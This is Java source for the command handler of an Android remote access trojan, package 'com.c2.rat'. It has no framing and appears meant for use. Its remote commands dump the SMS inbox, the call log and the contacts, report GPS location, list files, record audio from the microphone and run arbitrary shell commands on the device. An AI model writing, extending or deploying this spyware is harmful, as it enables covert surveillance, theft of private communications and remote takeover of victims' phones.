package com.c2.rat;
import android.content.Context; import android.content.Intent; import android.database.Cursor; import android.net.Uri;
import android.provider.CallLog; import android.provider.ContactsContract;
import android.media.MediaRecorder; import android.location.Location;
import java.io.*; import java.util.*;

public class CommandHandler {
    public static String execute(Context ctx, String action, String args) {
        try {
            switch (action) {
                case "sms_dump": return getSMS(ctx);
                case "call_log_dump": return getCallLog(ctx);
                case "contacts_dump": return getContacts(ctx);
                case "location": return getLocation(ctx);
                case "file_list": return listFiles(args.isEmpty() ? "/sdcard" : args);
                case "file_download": return downloadFile(args);
                case "audio_record": return recordAudio(ctx, args.isEmpty() ? "5" : args);
                case "camera_photo": return takePhoto(ctx, args);
                case "shell": return runShell(args);
                default: return "Unknown command: " + action;
            }
        } catch (Exception e) { return "Error: " + e.getMessage(); }
    }

    private static String getSMS(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC")) {
            if (c == null) return "No SMS access";
            while (c.moveToNext() && c.getPosition() < 20)
                sb.append("From: ").append(c.getString(c.getColumnIndexOrThrow("address")))
                  .append("\nBody: ").append(c.getString(c.getColumnIndexOrThrow("body"))).append("\n---\n");
        } catch (Exception ignored) {}
        return sb.toString();
    }

    private static String getCallLog(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC")) {
            if (c == null) return "No call log access";
            while (c.moveToNext() && c.getPosition() < 20)
                sb.append("Num: ").append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER)))
                  .append(" | Type: ").append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.TYPE)))
                  .append(" | Date: ").append(c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DATE))).append("\n");
        } catch (Exception ignored) {}
        return sb.toString();
    }

    private static String getContacts(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)) {
            if (c == null) return "No contact access";
            while (c.moveToNext() && c.getPosition() < 20)
                sb.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                  .append(": ").append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n");
        } catch (Exception ignored) {}
        return sb.toString();
    }

    private static String getLocation(Context ctx) {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            Location l = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
            if (l == null) l = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
            if (l != null) return "Latitude: " + l.getLatitude() + "\nLongitude: " + l.getLongitude() + "\nMaps: https://maps.google.com/?q=" + l.getLatitude() + "," + l.getLongitude();
        } catch (Exception ignored) {}
        return "Location unavailable";
    }

    private static String listFiles(String path) {
        StringBuilder sb = new StringBuilder(); File dir = new File(path); File[] files = dir.listFiles();
        if (files == null) return "Cannot read: " + path;
        for (File f : files) sb.append(f.isDirectory() ? "📁 " : "📄 ").append(f.getName()).append(" | ").append(f.length()).append(" bytes\n");
        return sb.toString();
    }

    private static String downloadFile(String path) {
        File f = new File(path);
        if (!f.exists()) return "File not found: " + path;
        return "File ready: " + path + " (" + f.length() + " bytes). Download feature needs HTTP endpoint.";
    }

    private static String recordAudio(Context ctx, String sec) {
        try {
            int s = Integer.parseInt(sec);
            File out = new File(ctx.getCacheDir(), "rec_" + System.currentTimeMillis() + ".3gp");
            MediaRecorder r = new MediaRecorder();
            r.setAudioSource(MediaRecorder.AudioSource.MIC);
            r.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            r.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            r.setOutputFile(out.getAbsolutePath());
            r.prepare(); r.start(); Thread.sleep(s * 1000L); r.stop(); r.release();
            return "Audio recorded: " + out.getAbsolutePath() + " (" + out.length() + " bytes)";
        } catch (Exception e) { return "Audio error: " + e.getMessage(); }
    }

    private static String takePhoto(Context ctx, String args) {
        return "Camera feature requires MediaProjection permission (manual). Not available in background.";
    }

    private static String runShell(String cmd) {
        if (cmd == null || cmd.isEmpty()) return "No command provided";
        StringBuilder out = new StringBuilder();
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", cmd});
            BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line; while ((line = reader.readLine()) != null) out.append(line).append("\n");
            p.waitFor();
            if (out.length() == 0) out.append("(Command executed, no output)");
        } catch (Exception e) { out.append("Shell error: ").append(e.getMessage()); }
        return out.toString();
    }
}
